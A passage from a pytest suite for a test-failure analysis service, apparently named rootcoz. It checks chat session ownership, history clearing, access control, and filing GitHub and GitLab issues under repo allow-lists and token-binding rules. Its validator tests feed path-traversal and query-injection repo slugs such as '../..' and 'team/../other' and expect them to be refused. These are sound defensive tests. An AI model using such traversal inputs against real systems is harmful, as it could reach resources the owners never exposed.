    assert hist.status_code == 200 and hist.json()["active_session"] is None
    assert [m["content"] for m in hist.json()["messages"]] == ["keep this history"]
    assert (
        test_client.post(path, json={"message": "no"}, headers=headers).status_code
        == 409
    )
    assert await storage.get_latest_chat_session(job_id, username) is None
    assert (
        await storage.get_ai_session_source("older-server", username, "claude")
        == "server"
    )

    async def start(**kwargs):
        await storage.save_ai_session_source(
            "fresh-server", username, kwargs["ai_provider"], "server"
        )
        return "fresh-server"

    stack, _ = _patch_chat_init_deps(
        admin=admin, init_side_effect=start, auth_header="Bearer test"
    )
    with stack:
        resp = test_client.post(
            f"{path}/init",
            json={"ai_provider": "claude", "ai_model": "sonnet-4"},
            headers=headers,
        )
    assert resp.status_code == (200 if admin else 202), resp.text
    if not admin:
        _await_preparation(test_client, path, headers=headers)
    assert (
        test_client.get(path, headers=headers).json()["active_session"][
            "credential_source"
        ]
        == "server"
    )


@pytest.mark.parametrize("admin", [False, True])
@pytest.mark.parametrize("legacy", [False, True])
async def test_orphan_history_can_start_without_losing_messages(
    test_client, temp_db_path, admin, legacy
):
    job_id = "orphan-job" if not admin else "__admin_chat__"
    path = "/api/admin/chat" if admin else f"/api/chat/{job_id}"
    if not admin:
        await _save_job(temp_db_path, job_id)
    await storage.add_chat_message(job_id, "user", "older turn", username="admin")
    if legacy:
        await _add_start_row(job_id, "admin", "legacy-unowned", source=None)
    history = test_client.get(path).json()
    assert history["active_session"] is None and history["total"] == 1 + int(legacy)
    assert [m["content"] for m in history["messages"]] == ["older turn"]
    assert bool(await storage.get_latest_chat_session(job_id, "admin")) == legacy

    async def create(**kwargs):
        await storage.save_ai_session_source(
            "new-orphan-session", "admin", kwargs["ai_provider"], "server"
        )
        return "new-orphan-session"

    stack, init = _patch_chat_init_deps(admin=admin, init_side_effect=create)
    with stack, patch("rootcoz.main.notify_chat_changed") as notify:
        body = {"ai_provider": "claude", "ai_model": "sonnet-4"}
        first = test_client.post(f"{path}/init", json=body)
        assert first.status_code == (200 if admin else 202) and first.json()[
            "ready"
        ] is bool(admin)
        if not admin:
            _await_preparation(test_client, path)
        assert notify.call_args_list and all(
            c == call(job_id, username="admin") for c in notify.call_args_list
        )
        before_retry = notify.call_count
        second = test_client.post(f"{path}/init", json=body)
        assert second.status_code == (200 if admin else 202)
        if not admin:
            _await_preparation(test_client, path)
        assert notify.call_count > before_retry and init.call_count == 1
    history = test_client.get(path).json()
    assert history["active_session"] == {
        "ai_provider": "claude",
        "ai_model": "sonnet-4",
        "credential_source": "server",
    }
    assert any(m["content"] == "older turn" for m in history["messages"])


@pytest.mark.parametrize("admin", [False, True])
async def test_clear_rejects_stale_same_model_session_without_leaking_id(
    test_client, temp_db_path, admin
):
    job_id = "clear-race-job" if not admin else "__admin_chat__"
    path = "/api/admin/chat" if admin else f"/api/chat/{job_id}"
    if not admin:
        await _save_job(temp_db_path, job_id)
    username, key = await storage.create_admin_user("clear-race-owner")
    test_client.cookies.clear()
    headers = {"Authorization": f"Bearer {key}"}

    await _add_start_row(job_id, username, "private-first-id")
    await _add_start_row(
        job_id, username, "private-first-id", source=None, content="visible reply"
    )
    first = test_client.get(path, headers=headers).json()
    old_ver = first["active_session_version"]
    assert old_ver and "private-first-id" not in str(first)
    assert test_client.delete(path, headers=headers).status_code == 409
    await _add_start_row(job_id, username, "private-second-id")
    second = test_client.get(path, headers=headers).json()
    assert second["active_session"] == first["active_session"]
    assert second["active_session_version"] != old_ver
    assert "private-second-id" not in str(second) and "private-first-id" not in str(
        second
    )
    assert (
        test_client.delete(path, headers={**headers, "If-Match": old_ver}).status_code
        == 409
    )
    assert await storage.get_latest_chat_session(job_id, username) is not None
    new_ver = second["active_session_version"]
    assert (
        test_client.delete(path, headers={**headers, "If-Match": new_ver}).status_code
        == 200
    )
    assert await storage.get_latest_chat_session(job_id, username) is None
    assert (
        test_client.delete(path, headers={**headers, "If-Match": new_ver}).status_code
        == 409
    )


@pytest.mark.parametrize("admin", [False, True])
async def test_clear_none_version_matches_only_orphan_history(
    test_client, temp_db_path, admin
):
    job_id = "clear-none-job" if not admin else "__admin_chat__"
    path = "/api/admin/chat" if admin else f"/api/chat/{job_id}"
    if not admin:
        await _save_job(temp_db_path, job_id)
    await storage.add_chat_message(job_id, "user", "orphan", username="admin")
    ver = test_client.get(path).json()["active_session_version"]
    cleared = test_client.delete(path, headers={"If-Match": ver})
    assert cleared.status_code == 200 and cleared.json()["deleted"] == 1

    await storage.add_chat_message(job_id, "user", "orphan-2", username="admin")
    none_ver = test_client.get(path).json()["active_session_version"]
    await _add_start_row(job_id, "admin", "new-after-empty")
    assert test_client.delete(path, headers={"If-Match": none_ver}).status_code == 409
    assert await storage.count_chat_messages(job_id, username="admin") == 2


async def test_session_availability_checks_ownership_grant_and_key(
    test_client, temp_db_path
):
    job_id = "availability-job"
    path = f"/api/chat/{job_id}"
    await _save_job(temp_db_path, job_id)
    username, key = await storage.create_admin_user("session-owner")
    test_client.cookies.clear()
    await storage.change_user_role(username, "reviewer")
    headers = {"Authorization": f"Bearer {key}"}
    await storage.save_ai_session_source("sid-other", "admin", "claude", "server")
    await storage.add_chat_message(
        job_id,
        "assistant",
        "",
        username=username,
        ai_provider="claude",
        ai_model="sonnet-4",
        session_id="sid-other",
    )
    assert test_client.get(path, headers=headers).json()["active_session"] is None

    await storage.save_ai_session_source("sid-server", username, "claude", "server")
    await storage.add_chat_message(
        job_id,
        "assistant",
        "",
        username=username,
        ai_provider="claude",
        ai_model="sonnet-4",
        session_id="sid-server",
    )
    assert test_client.get(path, headers=headers).json()["active_session"] is None
    await storage.set_user_can_use_server_providers(username, True)
    assert (
        test_client.get(path, headers=headers).json()["active_session"][
            "credential_source"
        ]
        == "server"
    )
    await storage.revoke_ai_session_source("sid-server")
    assert test_client.get(path, headers=headers).json()["active_session"] is None

    await storage.add_chat_message(
        job_id,
        "assistant",
        "",
        username=username,
        ai_provider="claude",
        ai_model="sonnet-4",
        session_id="legacy-unowned",
    )
    assert test_client.get(path, headers=headers).json()["active_session"] is None
    from rootcoz import ai_client as ai_client_module

    with patch.object(
        ai_client_module,
        "provider_accepts_user_keys",
        new_callable=AsyncMock,
        return_value=True,
    ):
        await storage.update_user_ai_credential(username, "claude", "valid-user-key")
        await storage.save_ai_session_source("sid-user", username, "claude", "user")
        await storage.add_chat_message(
            job_id,
            "assistant",
            "",
            username=username,
            ai_provider="claude",
            ai_model="sonnet-4",
            session_id="sid-user",
        )
        assert (
            test_client.get(path, headers=headers).json()["active_session"][
                "credential_source"
            ]
            == "user"
        )
        with patch.object(
            storage,
            "get_user_ai_credential_with_generation",
            new_callable=AsyncMock,
            return_value=("   ", 1),
        ):
            assert (
                test_client.get(path, headers=headers).json()["active_session"] is None
            )
        await storage.update_user_ai_credential(username, "claude", "rotated-user-key")
        assert test_client.get(path, headers=headers).json()["active_session"] is None


async def test_chat_availability_does_not_bypass_route_authorization(
    test_client, temp_db_path
):
    await _save_job(temp_db_path, "authorized-job")
    viewer, key = await storage.create_admin_user("history-viewer")
    await storage.change_user_role(viewer, "viewer")
    test_client.cookies.clear()
    headers = {"Authorization": f"Bearer {key}"}
    assert (
        test_client.get("/api/chat/authorized-job", headers=headers).status_code == 200
    )
    assert test_client.get("/api/admin/chat", headers=headers).status_code == 403
    assert (
        test_client.post(
            "/api/chat/authorized-job/init",
            headers=headers,
            json={"ai_provider": "claude", "ai_model": "sonnet-4"},
        ).status_code
        == 403
    )


class TestChatIssueRepoAllowList:
    """A job chat files only in that run's repos; an admin may name any (#407)."""

    _PARAMS: ClassVar[dict[str, Any]] = {
        "job_name": "job",
        "build_number": 1,
        "tests_repo_url": "https://github.com/org/tests",
        "additional_repos": [{"name": "lib", "url": "https://github.com/org/lib"}],
    }

    async def _save_run(self, temp_db_path: Path, job_id: str, params=None) -> str:
        with patch.object(storage, "DB_PATH", temp_db_path):
            await storage.save_result(
                job_id,
                "",
                "completed",
                {
                    "status": "completed",
                    "summary": "t",
                    "failures": [],
                    "request_params": dict(params or self._PARAMS),
                },
            )
        return job_id

    async def _reviewer(self, username: str = "repo-filer") -> dict[str, str]:
        _, api_key = await storage.create_user(username, role="reviewer")
        await storage.save_user_tokens(
            username,
            github_token="ghp_row_token",  # pragma: allowlist secret
        )
        return {"Authorization": f"Bearer {api_key}"}

    @classmethod
    async def _draft(cls, client, headers, *, job_id="", repo=None):
        body: dict[str, str] = {
            "target": "github",
            "title": "t",
            "body": "b",
            "conversation": job_id or "__admin_chat__",
            **({"job_id": job_id} if job_id else {}),
            **({"repo": repo} if repo is not None else {}),
        }
        return client.post("/api/chat-issue/propose", json=body, headers=headers)

    @classmethod
    async def _file(cls, client, headers, *, job_id: str = "", repo: str | None = None):
        proposal = await cls._draft(client, headers, job_id=job_id, repo=repo)
        assert proposal.status_code == 201, proposal.text
        p = proposal.json()
        user = await storage.get_user_by_key(
            headers["Authorization"].removeprefix("Bearer ").strip()
        )
        assert user is not None
        await storage.add_chat_message(
            job_id or "__admin_chat__",
            role="user",
            content=f"Yes, file it: {p['confirmation_code']}",
            username=user["username"],
        )
        return client.post(
            "/api/chat-issue",
            json={
                "target": "github",
                "title": p["title"],
                "body": p["body"],
                "confirmation_id": p["confirmation_id"],
                "confirmation_code": p["confirmation_code"],
                **({"repo": repo} if repo is not None else {}),
                **({"job_id": job_id} if job_id else {}),
            },
            headers=headers,
        )

    @staticmethod
    def _filed_repo(mock_create) -> str:
        assert mock_create.call_count == 1, mock_create.call_args
        return mock_create.call_args.kwargs["repo_url"]

    async def test_a_legacy_duplicate_setting_is_refused_with_the_names(
        self, test_client, temp_db_path: Path, github_issue_config
    ):
        from rootcoz.config import update_db_settings_cache

        job_id = await self._save_run(
            temp_db_path,
            "job-repo-duplicate",
            {
                "job_name": "job",
                "build_number": 1,
                "tests_repo_url": "https://github.com/org/tests",
            },
        )
        update_db_settings_cache(
            {
                "additional_repos": (
                    "shared-infra:https://example.com/a/shared-infra,"
                    "shared-infra:https://example.com/b/shared-infra"
                )
            }
        )
        resp = await self._draft(
            test_client, await self._reviewer("dup-filer"), job_id=job_id
        )
        assert resp.status_code == 422
        assert "Duplicate additional repo names: shared-infra" in resp.json()["detail"]

    @pytest.mark.parametrize(
        ("repo", "expected_url"),
        [
            (None, "https://github.com/org/tests"),
            ("org/tests", "https://github.com/org/tests"),
            ("org/lib", "https://github.com/org/lib"),
        ],
    )
    async def test_allowed_run_repos_are_accepted(
        self, test_client, temp_db_path: Path, github_issue_config, repo, expected_url
    ):
        job_id = await self._save_run(temp_db_path, "job-repo-accept")
        headers = await self._reviewer()
        with patch("rootcoz.main.create_github_issue") as mock_create:
            mock_create.return_value = {"url": f"{expected_url}/issues/7", "number": 7}
            response = await self._file(test_client, headers, job_id=job_id, repo=repo)
        assert response.status_code == 201, response.text
        assert response.json()["url"] == f"{expected_url}/issues/7"
        assert response.json()["number"] == 7
        assert self._filed_repo(mock_create) == expected_url

    @pytest.mark.parametrize(
        ("params", "job_id", "repo", "inc", "exc"),
        [
            (
                None,
                "j-foreign",
                "someone/elsewhere",
                ("someone/elsewhere", "org/tests", "org/lib"),
                (),
            ),
            (None, "j-default", "org/repo", ("org/repo", "org/lib, org/tests"), ()),
            (
                {
                    "job_name": "j",
                    "build_number": 1,
                    "tests_repo_url": "",
                    "additional_repos": [
                        {"name": "lib", "url": "https://github.com/org/lib"}
                    ],
                },
                "j-norepo",
                None,
                ("no GitHub test repository", "org/lib"),
                ("org/repo",),
            ),
            (None, "", "org/tests", ("must be tied to a run",), ()),
        ],
    )
    async def test_disallowed_repos_and_non_admin_without_run_refused(
        self,
        test_client,
        temp_db_path: Path,
        github_issue_config,
        params,
        job_id,
        repo,
        inc,
        exc,
    ):
        """Foreign repos, server default, missing run repo, and non-admin without run are refused."""
        if job_id:
            await self._save_run(temp_db_path, job_id, params)
        headers = await self._reviewer("refusal-filer")
        with patch("rootcoz.main.create_github_issue") as mock_create:
            response = await self._draft(test_client, headers, job_id=job_id, repo=repo)
        assert response.status_code == 400, response.text
        detail = response.json()["detail"]
        assert all(s in detail for s in inc)
        assert all(s not in detail for s in exc)
        mock_create.assert_not_called()

    @pytest.mark.parametrize(
        "bad",
        [
            "https://github.com/org/tests",
            "tests",
            "owner/..",
            "owner/.",
            "../..",
            "üñî/çødé",
            "--/--",
        ],
    )
    async def test_a_malformed_repo_is_refused_as_a_url_or_a_bare_name(
        self, test_client, github_issue_config, bad: str
    ):
        headers = await self._reviewer("slug")
        response = test_client.post(
            "/api/chat-issue/propose",
            json={"target": "github", "title": "t", "body": "b", "repo": bad},
            headers=headers,
        )
        assert response.status_code == 400, response.text
        assert "'owner/name'" in response.json()["detail"]

    @pytest.mark.parametrize(
        "repo", ["org/repo", "any/where", "my-org/rootcoz.ci-tools"]
    )
    async def test_an_admin_may_name_any_repo(
        self, test_client, temp_db_path: Path, github_issue_config, repo: str
    ):
        """Every GitHub-shaped slug is accepted for admins, including server default."""
        admin, api_key = await storage.create_admin_user("repo-admin")
        await storage.save_user_tokens(
            admin,
            github_token="ghp_row_token",  # pragma: allowlist secret
        )
        headers = {"Authorization": f"Bearer {api_key}"}
        with patch("rootcoz.main.create_github_issue") as mock_create:
            mock_create.return_value = {
                "url": f"https://github.com/{repo}/issues/4",
                "number": 4,
            }
            response = await self._file(test_client, headers, repo=repo)
        assert response.status_code == 201, response.text
        assert self._filed_repo(mock_create) == f"https://github.com/{repo}"

    async def test_a_run_repo_alone_is_enough_to_offer_and_file(
        self, test_client, temp_db_path: Path
    ):
        """No TESTS_REPO_URL: the run's own repo is a destination, so the tool is offered."""
        from rootcoz.config import get_settings
        from rootcoz.main import _chat_tracker_state, _job_issue_repo_slugs

        job_id = await self._save_run(temp_db_path, "job-repo-only")
        _default, slugs = _job_issue_repo_slugs(self._PARAMS)
        targets, unavailable = _chat_tracker_state(
            get_settings(),
            {"github_token": "ghp_row_token"},  # pragma: allowlist secret
            github_repo_available=bool(slugs),
        )
        assert "github" in targets, unavailable
        headers = await self._reviewer("repo-only")
        with patch("rootcoz.main.create_github_issue") as mock_create:
            mock_create.return_value = {
                "url": "https://github.com/org/tests/issues/5",
                "number": 5,
            }
            response = await self._file(test_client, headers, job_id=job_id)
        assert response.status_code == 201, response.text
        assert self._filed_repo(mock_create) == "https://github.com/org/tests"

    @pytest.mark.parametrize(
        ("analysis_type", "own_fields"),
        [
            ("prow", {"prow_job_name": "periodic-job", "build_id": "123"}),
            ("raw", {"failures": [{"test_name": "t", "error_message": "boom"}]}),
            ("file", {"raw_xml": "<testsuite name='s'/>"}),
        ],
    )
    def test_every_analysis_type_replays_the_fields_its_validator_needs(
        self, analysis_type: str, own_fields: dict[str, Any]
    ):
        from rootcoz.main import _job_issue_repo_slugs

        default, slugs = _job_issue_repo_slugs(
            {
                "analysis_type": analysis_type,
                "tests_repo_url": "https://github.com/org/tests",
                **own_fields,
            }
        )
        assert default == "org/tests"
        assert slugs == frozenset({"org/tests"})

    def test_an_unreplayable_run_names_the_missing_field_in_the_log(self):
        from rootcoz.main import _job_issue_repo_slugs

        with patch("rootcoz.main.logger.warning") as warn:
            default, slugs = _job_issue_repo_slugs(
                {
                    "analysis_type": "prow",
                    "tests_repo_url": "https://github.com/org/tests",
                }
            )
        assert (default, slugs) == ("", frozenset())
        assert "prow_job_name is required for type=prow" in str(warn.call_args)


class TestGitLabChatIssues:
    """Full GitLab parity on /api/chat-issue/propose and /api/chat-issue."""

    _GITLAB_URL = "https://gitlab.example.com"
    _RUN_PARAMS: ClassVar[dict[str, Any]] = {
        "analysis_type": "jenkins",
        "job_name": "gl-job",
        "build_number": 7,
        "tests_repo_url": "https://gitlab.example.com/team/sub/tests",
        "additional_repos": [
            {"name": "app", "url": "https://gitlab.example.com/team/app"},
        ],
    }

    async def _save_run(self, temp_db_path: Path, job_id: str) -> str:
        await storage.save_result(
            job_id,
            "http://jenkins/job/gl-job/7/",
            "completed",
            {
                "job_name": "gl-job",
                "build_number": 7,
                "request_params": self._RUN_PARAMS,
            },
        )
        return job_id

    async def _user(
        self,
        username: str,
        *,
        role: str = "reviewer",
        gitlab_token: str = "glpat-caller-123",  # pragma: allowlist secret
        gitlab_token_url: str = _GITLAB_URL,
    ) -> dict[str, str]:
        if role == "admin":
            _, api_key = await storage.create_admin_user(username)
        else:
            _, api_key = await storage.create_user(username, role=role)
        if gitlab_token:
            await storage.save_user_tokens(
                username,
                gitlab_token=gitlab_token,
                gitlab_token_url=gitlab_token_url,
            )
        return {"Authorization": f"Bearer {api_key}"}

    @staticmethod
    @contextlib.contextmanager
    def _gitlab_env(**extra: str):
        from rootcoz.config import clear_settings_cache

        env = {
            "ENABLE_GITLAB_ISSUES": "true",
            "GITLAB_URL": TestGitLabChatIssues._GITLAB_URL,
            **extra,
        }
        with patch.dict(os.environ, env, clear=False):
            clear_settings_cache()
            try:
                yield
            finally:
                clear_settings_cache()

    @pytest.mark.parametrize(
        ("role", "use_job", "repo", "expected_url"),
        [
            pytest.param(
                "reviewer",
                True,
                "",
                "https://gitlab.example.com/team/sub/tests",
                id="job-chat-default-nested-repo",
            ),
            pytest.param(
                "reviewer",
                True,
                "team/app",
                "https://gitlab.example.com/team/app",
                id="job-chat-additional-repo",
            ),
            pytest.param(
                "reviewer",
                True,
                "Team/Sub/Tests",
                "https://gitlab.example.com/team/sub/tests",
                id="job-chat-case-insensitive-canonical-repo",
            ),
            pytest.param(
                "admin",
                False,
                "other/nested/project",
                "https://gitlab.example.com/other/nested/project",
                id="admin-arbitrary-nested-repo",
            ),
        ],
    )
    async def test_propose_and_create_gitlab_chat_issue(
        self,
        test_client,
        temp_db_path: Path,
        role: str,
        use_job: bool,
        repo: str,
        expected_url: str,
    ):
        job_id = await self._save_run(temp_db_path, "job-gl-chat") if use_job else ""
        headers = await self._user(f"gl-filer-{role}-{int(use_job)}", role=role)
        propose_body: dict[str, Any] = {
            "target": "gitlab",
            "title": "GitLab failure",
            "body": "Details",
            "repo": repo,
            "job_id": job_id,
        }
        with (
            self._gitlab_env(
                TESTS_REPO_URL="https://gitlab.example.com/server/default"
            ),
            patch(
                "rootcoz.main.create_gitlab_issue",
                new_callable=AsyncMock,
                return_value={
                    "url": f"{expected_url}/-/issues/42",
                    "number": 42,
                    "title": "GitLab failure",
                },
            ) as mock_create,
        ):
            prop = test_client.post(
                "/api/chat-issue/propose", json=propose_body, headers=headers
            )
            assert prop.status_code == 201, prop.text
            draft = prop.json()
            assert draft["target"] == "gitlab"
            assert "create_gitlab_issue" in draft["preview"]
            assert self._GITLAB_URL in draft["preview"]
            assert draft["destination"]["gitlab_url"] == self._GITLAB_URL
            assert draft["repo"] == expected_url.removeprefix(f"{self._GITLAB_URL}/")

            created = test_client.post(
                "/api/chat-issue",
                json={
                    **propose_body,
                    "confirmation_id": draft["confirmation_id"],
                    "confirmation_code": draft["confirmation_code"],
                },
                headers=headers,
            )

        assert created.status_code == 201, created.text
        assert created.json()["number"] == 42
        assert created.json()["repo"] == draft["repo"]
        mock_create.assert_awaited_once()
        assert mock_create.call_args.kwargs["repo_url"] == expected_url
        assert mock_create.call_args.kwargs["gitlab_url"] == self._GITLAB_URL
        assert mock_create.call_args.kwargs["gitlab_token"] == "glpat-caller-123"

    @pytest.mark.parametrize(
        "pat_suffix",
        [
            pytest.param("a1b2c3d4e5f6g7h8i9j0", id="classic-glpat"),
            pytest.param(
                "a1b2c3d4e5f6g7h8i9j0.01.170abcd12",
                id="routable-glpat",
            ),
        ],
    )
    async def test_propose_and_create_gitlab_chat_issue_scrubs_standalone_pat(
        self, test_client, temp_db_path: Path, pat_suffix: str
    ):
        job_id = await self._save_run(temp_db_path, "job-gl-scrub")
        leaked_pat = "glpat-" + pat_suffix
        headers = await self._user(f"gl-scrub-{len(leaked_pat)}", role="reviewer")
        body_with_pat = f"Pipeline failed after using {leaked_pat}. Please investigate."
        expected_scrubbed = (
            "Pipeline failed after using [REDACTED_GITLAB_TOKEN]. Please investigate."
        )
        propose_body: dict[str, Any] = {
            "target": "gitlab",
            "title": "GitLab failure",
            "body": body_with_pat,
            "repo": "team/sub/tests",
            "job_id": job_id,
        }
        with (
            self._gitlab_env(
                TESTS_REPO_URL="https://gitlab.example.com/server/default"
            ),
            patch(
                "rootcoz.main.create_gitlab_issue",
                new_callable=AsyncMock,
                return_value={
                    "url": "https://gitlab.example.com/team/sub/tests/-/issues/99",
                    "number": 99,
                    "title": "GitLab failure",
                },
            ) as mock_create,
        ):
            prop = test_client.post(
                "/api/chat-issue/propose", json=propose_body, headers=headers
            )
            assert prop.status_code == 201, prop.text
            draft = prop.json()
            assert leaked_pat not in draft["preview"]
            assert expected_scrubbed in draft["preview"]

            created = test_client.post(
                "/api/chat-issue",
                json={
                    **propose_body,
                    "confirmation_id": draft["confirmation_id"],
                    "confirmation_code": draft["confirmation_code"],
                },
                headers=headers,
            )

        assert created.status_code == 201, created.text
        mock_create.assert_awaited_once()
        outbound_body = mock_create.call_args.kwargs["body"]
        assert leaked_pat not in outbound_body
        assert expected_scrubbed in outbound_body

    @pytest.mark.parametrize(
        "new_gitlab_url",
        [
            pytest.param("https://gitlab-b.example.com:8443/sub", id="different-host"),
            pytest.param("https://gitlab-a.example.com:9443/sub", id="different-port"),
            pytest.param(
                "https://gitlab-a.example.com:8443/other", id="different-base-path"
            ),
        ],
    )
    async def test_gitlab_url_change_between_propose_and_create_invalidates_draft(
        self, test_client, new_gitlab_url: str
    ):
        initial_url = "https://gitlab-a.example.com:8443/sub"
        username = f"gl-url-shift-{abs(hash(new_gitlab_url)) % 10000}"
        headers = await self._user(username, role="admin", gitlab_token_url=initial_url)
        body = {
            "target": "gitlab",
            "title": "GitLab failure",
            "body": "Details",
            "repo": "team/tests",
        }
        with self._gitlab_env(GITLAB_URL=f"{initial_url}/"):
            prop = test_client.post(
                "/api/chat-issue/propose", json=body, headers=headers
            )
            assert prop.status_code == 201, prop.text
            draft = prop.json()
            assert draft["destination"]["gitlab_url"] == initial_url
            assert initial_url in draft["preview"]

        # Even if the caller re-binds their token to the new instance, the
        # draft approved for initial_url must still be rejected as mismatched.
        await storage.save_user_tokens(
            username,
            gitlab_token="glpat-caller-123",  # pragma: allowlist secret
            gitlab_token_url=new_gitlab_url,
        )
        with (
            self._gitlab_env(GITLAB_URL=new_gitlab_url),
            patch(
                "rootcoz.main.create_gitlab_issue", new_callable=AsyncMock
            ) as mock_create,
        ):
            resp = test_client.post(
                "/api/chat-issue",
                json={
                    **body,
                    "confirmation_id": draft["confirmation_id"],
                    "confirmation_code": draft["confirmation_code"],
                },
                headers=headers,
            )

        assert resp.status_code == 400, resp.text
        mock_create.assert_not_awaited()

    async def test_gitlab_chat_issue_504_spends_confirmation(self, test_client):
        headers = await self._user("gl-chat-504", role="admin")
        body = {
            "target": "gitlab",
            "title": "Gateway timeout failure",
            "body": "Details",
            "repo": "team/tests",
        }
        req = httpx.Request(
            "POST",
            f"{self._GITLAB_URL}/api/v4/projects/team%2Ftests/issues",
        )
        fake_client = AsyncMock()
        fake_client.__aenter__.return_value = fake_client
        fake_client.__aexit__.return_value = False
        fake_client.post.return_value = httpx.Response(
            504, text="Gateway Timeout", request=req
        )

        with (
            self._gitlab_env(),
            patch("rootcoz.gitlab.httpx.AsyncClient", return_value=fake_client),
        ):
            prop = test_client.post(
                "/api/chat-issue/propose", json=body, headers=headers
            )
            assert prop.status_code == 201, prop.text
            draft = prop.json()

            confirm_payload = {
                **body,
                "confirmation_id": draft["confirmation_id"],
                "confirmation_code": draft["confirmation_code"],
            }
            first = test_client.post(
                "/api/chat-issue", json=confirm_payload, headers=headers
            )
            assert first.status_code == 502, first.text
            assert "not filed" not in first.json()["detail"]

            # The 504 may have already filed the issue, so the confirmation is spent.
            fake_client.post.return_value = httpx.Response(
                201,
                json={
                    "iid": 99,
                    "title": body["title"],
                    "web_url": f"{self._GITLAB_URL}/team/tests/-/issues/99",
                },
                request=req,
            )
            retry = test_client.post(
                "/api/chat-issue", json=confirm_payload, headers=headers
            )

        assert retry.status_code == 400, retry.text
        assert fake_client.post.await_count == 1

    @pytest.mark.parametrize(
        "bad_repo",
        [
            "https://gitlab.example.com/team/app",
            "single-segment",
            "team/../other",
            "team/./app",
            "-team/app",
            "team/-app",
            "team/app?x=1",
            "team/app#frag",
            "team\\app",
            "team/app with space",
        ],
    )
    async def test_malformed_gitlab_repo_slug_rejected(
        self, test_client, bad_repo: str
    ):
        headers = await self._user("gl-slug-user")
        with self._gitlab_env():
            resp = test_client.post(
                "/api/chat-issue/propose",
                json={
                    "target": "gitlab",
                    "title": "t",
                    "body": "b",
                    "repo": bad_repo,
                },
                headers=headers,
            )
        assert resp.status_code == 400, resp.text
        assert "GitLab project path" in resp.json()["detail"]

    @pytest.mark.parametrize("repo", ["server/default", "Team/Other"])
    async def test_job_chat_refuses_unapproved_gitlab_repo(
        self, test_client, temp_db_path: Path, repo: str
    ):
        job_id = await self._save_run(temp_db_path, "job-gl-allow")
        headers = await self._user("gl-allow-user")
        with self._gitlab_env(
            TESTS_REPO_URL="https://gitlab.example.com/server/default"
        ):
            resp = test_client.post(
                "/api/chat-issue/propose",
                json={
                    "target": "gitlab",
                    "title": "t",
                    "body": "b",
                    "repo": repo,
                    "job_id": job_id,
                },
                headers=headers,
            )
        assert resp.status_code == 400, resp.text
        assert "not available to this chat" in resp.json()["detail"]

    async def test_gitlab_deployment_token_refused_and_audited_as_denied(
        self, test_client
    ):
        deploy_tok = "glpat-deploy-secret-999"  # pragma: allowlist secret
        headers = await self._user(
            "gl-deploy-admin", role="admin", gitlab_token=deploy_tok
        )
        body = {
            "target": "gitlab",
            "title": "Sensitive title",
            "body": "Sensitive body",
            "repo": "team/tests",
        }
        with (
            self._gitlab_env(
                GITLAB_TOKEN=deploy_tok,
                TESTS_REPO_URL="https://gitlab.example.com/team/tests",
            ),
            patch("rootcoz.gitlab.httpx.AsyncClient") as async_client,
        ):
            prop = test_client.post(
                "/api/chat-issue/propose", json=body, headers=headers
            )
            resp = test_client.post(
                "/api/chat-issue",
                json={
                    **body,
                    "confirmation_id": "nonexistent",
                    "confirmation_code": "ABCDEF",
                },
                headers=headers,
            )
        async_client.assert_not_called()
        for r in (prop, resp):
            assert r.status_code == 400, r.text
            assert "deployment" in r.json()["detail"].lower()
        events = (await storage.list_audit_events(action="issue.create"))["events"]
        denied_steps = {
            e["details"].get("step")
            for e in events
            if e["outcome"] == "denied"
            and e["target_type"] == "chat"
            and e["details"].get("tracker") == "gitlab"
            and e["details"].get("reason") == "deployment_credential_refused"
        }
        assert {"propose", "create"}.issubset(denied_steps)

    @pytest.mark.parametrize(
        ("role", "allowed_users"),
        [
            pytest.param("viewer", "", id="viewer-refused"),
            pytest.param("reviewer", "someone-else", id="outside-allowed-users"),
        ],
    )
    async def test_gitlab_chat_issue_access_control(
        self, test_client, role: str, allowed_users: str
    ):
        headers = await self._user(f"gl-acl-{role}", role=role)
        with self._gitlab_env(ALLOWED_USERS=allowed_users):
            for path in ("/api/chat-issue/propose", "/api/chat-issue"):
                resp = test_client.post(
                    path,
                    json={"target": "gitlab", "title": "t", "body": "b"},
                    headers=headers,
                )
                assert resp.status_code == 403, (path, resp.text)

    @pytest.mark.parametrize(
        "stored_url",
        [
            pytest.param("https://gitlab-a.example.com", id="different-instance"),
            pytest.param("", id="unbound-legacy-token"),
        ],
    )
    async def test_gitlab_chat_issue_refuses_mismatched_or_unbound_token(
        self, test_client, stored_url: str
    ):
        """Chat tracker gating, propose, and create refuse mismatched/unbound GitLab tokens with zero HTTP calls."""
        from rootcoz.config import get_settings
        from rootcoz.main import _chat_tracker_state

        gitlab_b = "https://gitlab-b.example.com"
        tok = "glpat-chat-bound-123"  # pragma: allowlist secret
        username = f"gl-chat-bind-{'diff' if stored_url else 'unbound'}"
        headers = await self._user(
            username,
            role="admin",
            gitlab_token=tok,
            gitlab_token_url=stored_url,
        )
        body = {
            "target": "gitlab",
            "title": "Flaky test",
            "body": "Failure details",
            "repo": "team/tests",
        }

        with (
            self._gitlab_env(
                GITLAB_URL=gitlab_b,
                TESTS_REPO_URL=f"{gitlab_b}/team/tests",
            ),
            patch("rootcoz.gitlab.httpx.AsyncClient") as async_client,
        ):
            targets, unavailable = _chat_tracker_state(
                get_settings(),
                await storage.get_user_tokens(username),
                github_repo_available=False,
                gitlab_repo_available=True,
                gitlab_token_url=stored_url,
            )
            assert "gitlab" not in targets
            assert unavailable["gitlab"] == "gitlab_instance_mismatch"

            prop = test_client.post(
                "/api/chat-issue/propose", json=body, headers=headers
            )
            create = test_client.post(
                "/api/chat-issue",
                json={
                    **body,
                    "confirmation_id": "nonexistent",
                    "confirmation_code": "ABCDEF",
                },
                headers=headers,
            )
            async_client.assert_not_called()
            assert prop.status_code == 400, prop.text
            assert "Profile Settings" in prop.json()["detail"]
            assert create.status_code == 400, create.text
            assert "Profile Settings" in create.json()["detail"]

            # Re-saving under gitlab_b re-binds the token and unblocks propose + create.
            resave = test_client.put(
                "/api/user/tokens",
                json={"gitlab_token": tok},
                headers=headers,
            )
            assert resave.status_code == 200, resave.text
            fake_client = AsyncMock()
            fake_client.__aenter__.return_value = fake_client
            fake_client.__aexit__.return_value = False
            fake_client.post.return_value = httpx.Response(
                201,
                json={
                    "web_url": f"{gitlab_b}/team/tests/-/issues/12",
                    "iid": 12,
                    "title": body["title"],
                },
                request=httpx.Request(
                    "POST", f"{gitlab_b}/api/v4/projects/team%2Ftests/issues"
                ),
            )
            async_client.return_value = fake_client

            ok_prop = test_client.post(
                "/api/chat-issue/propose", json=body, headers=headers
            )
            assert ok_prop.status_code == 201, ok_prop.text
            draft = ok_prop.json()
            ok_create = test_client.post(
                "/api/chat-issue",
                json={
                    **body,
